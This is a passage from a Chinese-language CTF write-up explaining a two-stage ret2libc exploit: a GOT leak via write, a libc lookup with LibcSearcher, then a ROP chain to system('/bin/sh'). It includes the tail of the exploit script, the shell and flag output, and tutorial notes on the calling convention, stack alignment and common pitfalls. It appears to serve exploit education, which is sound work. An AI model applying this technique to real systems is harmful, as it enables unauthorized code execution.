payload += p64(system)                     # system("/bin/sh")
io.sendline(payload)
io.interactive()
```

`system` 只需要一个参数，所以不需要 `pop rsi`，更不需要 `rdx`。链子执行顺序：

```text
vulnerable_function 的 ret
  → ret                  （调整 rsp % 16）
  → pop rdi; ret         （rdi = "/bin/sh"）
  → system               （system("/bin/sh")）
```

图 14 的 debug 输出里，`Sent 0xa9 bytes` 对应第二段 payload 的长度：

```text
136（填充）+ 8（ret）+ 8（pop rdi）+ 8（/bin/sh）+ 8（system）= 168
168 + 1（sendline 的换行）= 169 = 0xa9
```

拿到 shell 之后：

```text
$ cat /flag
CTF2{7d94ad7a-fece-43d1-8c21-15cecd0a2e8f}
```

这道题的完整链路到这里就闭环了：

```text
溢出覆盖返回地址
  → 第一段 write(1, write_got, 0x200) 泄露三个 libc 地址
  → 回到 vulnerable_function，拿到第二次输入机会
  → LibcSearcher 反查版本，算 libc_base
  → 第二段 ret; pop rdi; /bin/sh; system
  → shell
```

## 知识点补充

### 1. SysV 传参规则与 caller-saved

64 位 Linux 下，整数/指针参数按顺序走寄存器：

| 参数 | 寄存器 |
| --- | --- |
| 第 1 个 | `rdi` |
| 第 2 个 | `rsi` |
| 第 3 个 | `rdx` |
| 第 4 个 | `rcx` |
| 第 5 个 | `r8` |
| 第 6 个 | `r9` |
| 返回值 | `rax` |

其中 `rax`、`rcx`、`rdx`、`rsi`、`rdi`、`r8`~`r11` 是 **caller-saved**：函数可以随便改，调用者不能假设调用后还保留原值。

这题能“借” `rdx`，靠的是 `read` 的实现恰好没改它，不是 ABI 保证。这是逆向题里常见的“利用实现细节”，换环境要重新验证。

### 2. `read` 之后 `rdx` 为什么还在

```text
用户态：rdi=0, rsi=buf, rdx=0x200
  → glibc read wrapper
    → mov eax, 0      （SYS_read）
    → syscall
      内核读数据，返回字节数到 rax
      只破坏 rcx、r11；rdx 原样保留
    → 检查返回值，ret
```

第一次调用还要经过 PLT 解析器。x86-64 的 `_dl_runtime_resolve` 会保存并恢复参数寄存器（包括 `rdi`、`rsi`、`rdx`），所以即使是第一次调用，`rdx` 也不会丢。

验证方法：

```text
b *0x400619
c
p/x $rdx
```

如果显示 `0x200`，说明可以借；如果被改成了别的值，就得另想办法。

### 3. GOT / PLT 与 lazy binding

| 名称 | 是什么 | 地址固定吗 |
| --- | --- | --- |
| `write@plt` | 跳板代码，`jmp [write@got]` | 固定（No PIE） |
| `write@got` | 存真实地址的槽，**槽的地址** | 固定（No PIE） |
| `[write@got]` | 槽里的**值**，第一次调用前是 PLT 桩，之后是 libc 地址 | 每次运行可能变 |

`.got.plt` 的布局：

```text
0x600a40  GOT[0]  .dynamic
0x600a48  GOT[1]  link_map
0x600a50  GOT[2]  解析器入口
0x600a58  write
0x600a60  read
0x600a68  __libc_start_main
0x600a70  __gmon_start__
```

槽位顺序 = `.rela.plt` 里的条目顺序。所以“`write` 排第一”不是巧合，是链接器按重定位表分配的结果。

### 4. 泄露一个符号 vs 泄露多个符号

| 方式 | 优点 | 缺点 |
| --- | --- | --- |
| 只泄露一个 | payload 短，接收简单 | 候选多，可能选错版本 |
| 一次 dump 多个 | 多组相对偏移约束，候选少；还能互相验证 | 需要一次输出足够长，接收要精确 |

这题 `rdx = 0x200` 白给，正好适合一次 dump 三个。三个地址算出来的 `libc_base` 应该完全一致，可以拿来交叉验证。

### 5. `write` 和 `puts` 泄露的区别

| 函数 | 参数 | 遇到 `\x00` | 适合 |
| --- | --- | --- | --- |
| `write` | `fd`、`buf`、`count` | 照写不误 | dump 一整片二进制 |
| `puts` | `s` | 停止 | 打印单个地址的低 6 字节 |

`puts` 只需要一个 `pop rdi`，但会在第一个 `\x00` 处停下；`write` 需要三个参数，但二进制安全、长度可控。这题 `rdx` 已经白给，用 `write` 更划算。

### 6. 栈对齐速查

> 通过 ROP 进入 libc 函数时，如果进入那一刻 `rsp % 16 == 0`，就在链子最前面加一个 `ret`。

因为每个 `ret` / `pop` 都让 `rsp` 移动 8，加一个 `ret` 会把后面所有槽位的奇偶整体翻转。

验证方法：

- gdb 在目标函数入口下断点，`p $rsp & 0xf`；
- 跑起来看是不是崩在 `movaps` 附近；
- 加一个 `ret` 再试。

注意：第一段的 `ret` 可能让 `write` 本身处于“不对齐”的入口，但只要 `write` 不用 SSE 对齐栈就能跑；真正必须对齐的是第二段的 `system`。

### 7. LibcSearcher 的局限

- 只凭低位匹配，一个地址的候选可能很多；
- 数据库不一定覆盖最新或冷门的 libc；
- 选错版本 → 偏移错 → 第二段崩。

更现代的替代方案：

| 方式 | 特点 |
| --- | --- |
| 题目给 libc | 最准，直接 `ELF()` 读符号 |
| `LibcSearcher` | 离线、脚本化，候选要手动选 |
| libc.rip / libc-database | 在线按符号 + 地址查，数据更新 |
| `pwninit` / `patchelf` | 本地把二进制和 libc、ld 配好，方便调试 |

## 几个容易踩的坑

| # | 坑 | 现象 | 正确做法 |
| --- | --- | --- | --- |
| 1 | 偏移只写 128 | 返回地址没覆盖到 | `128 + 8 = 136` |
| 2 | 找不到 `pop rdx` 就卡住 | 以为题做不了 | 回头看 `read` 之前的 `mov edx, 0x200` |
| 3 | `pop rsi; pop r15; ret` 少填一个值 | 链子整体错位，跳到参数上 | `rsi` 和 `r15` 各给 8 字节 |
| 4 | 参数传 `write_plt` | 打印出 PLT 机器码 | 传 `elf.got['write']` |
| 5 | 泄露没调用过的 GOT 槽 | 泄露值是 `0x400...`，第二段崩 | 选已经调用过的函数 |
| 6 | 用 `recv(0x200)` 收泄露 | 短读导致切片偏移全错 | 用 `recvn(0x200)` |
| 7 | 第二段忘记链首 `ret` | 崩在 `system` 的 `movaps` | 链首加一个普通 `ret` |
| 8 | 第一段不回 `vul_func` | 进程结束，没有第二次输入 | 链尾放 `p64(vul_func)` |
| 9 | 第二段发之前没收 `Input:\n` | 只是多一行残留，不影响打 | `recvuntil(b"Input:\n")` |
| 10 | 选 32 位 libc | `system` 地址错，段错误 | 看 ELF Class，选 `amd64` |
| 11 | 用 `p32` 拼 64 位地址 | 地址被截断 | 4 字节变量用 `p32`，地址用 `p64` |
| 12 | 远程忘记 `ssl=True` | 连接被重置 / 卡住 | 按靶场要求加 `ssl=True, sni=HOST` |

## 完整流程速查

| 步骤 | 目的 | 操作 | 结果 |
| --- | --- | --- | --- |
| 1 | 看结构 | `file` / `checksec` / IDA | 64 位、No Canary、NX、No PIE |
| 2 | 找溢出 | 看 `vulnerable_function` | `buf[128]`，`read 0x200` |
| 3 | 数偏移 | 画栈图 | `128 + 8 = 136` |
| 4 | 找 gadget | ROPgadget | `pop rdi; ret`、`pop rsi; pop r15; ret`、`ret` |
| 5 | 发现缺口 | `grep pop rdx` | 没有 `pop rdx` |
| 6 | 借寄存器 | 看 `read` 前的 `mov edx, 0x200` | `rdx` 白给 |
| 7 | 第一段 | `write(1, write_got, 0x200)` | 泄露 write / read / `__libc_start_main` |
| 8 | 查 libc | `LibcSearcher` + 两个 `add_condition` | 选中 2.23 amd64 |
| 9 | 算地址 | `libc_base + dump(...)` | `system`、`/bin/sh` |
| 10 | 第二段 | `ret; pop rdi; /bin/sh; system` | shell |
| 11 | 拿 flag | `cat /flag` | flag 到手 |

## 小结

这道题把 ret2libc 里几个容易混的点串在了一起：

- **没有 `system` 不代表不能打**：动态链接的程序，`system` 在 libc 里，泄露一个已知函数就能算出整个 libc；
- **参数寄存器凑不齐，先别急着找 gadget**：`read` 之前留下的 `rdx = 0x200` 就是白给的第三个参数，这是本题的核心；
- **“借寄存器”依赖实现细节**：`rdx` 是 caller-saved，能活下来是因为 glibc `read` 和 PLT 解析器恰好不动它，换环境要重新确认；
- **GOT 必须先解析**：没调用过的函数，GOT 里还是 PLT 桩，泄露出来是 `0x400...`；
- **一次 dump 多个符号**：`write` 排在 `.got.plt` 第一位，`0x200` 字节刚好把三个符号一起带出来；
- **`recvn` 而不是 `recv`**：TCP 会短读，按固定偏移切片时必须读满；
- **栈对齐是在调奇偶**：链首的 `ret` 是为了让第二段的 `system` 在 `rsp % 16 == 8` 时进入。

最后留三个问题，你可以自己想一想：

1. 如果这题连 `read` 都没有（只有一个 `gets`，没有现成的 `mov edx, ...`），你还能从哪里“借”到一个可控的 `rdx`？
2. 如果 `write` 不是 `.got.plt` 的第一个槽位，而是排在 `read` 后面，`elf.got['write'] - write_got` 这个偏移还成立吗？如果不成立，接收和切片要怎么改？
3. 如果第一段泄露完之后不回 `vulnerable_function`，而是回 `main`，栈对齐会怎么变？第二段还需要链首的 `ret` 吗？

下一步可以练：带 Canary 的 ret2libc（先泄露 Canary 再溢出）、给了 libc 文件的版本（不用 LibcSearcher，直接 `ELF()` 读偏移），以及把第一段改成 `puts` 泄露单个地址、体会一下 `\x00` 截断和 `recvn(6)` 的区别。
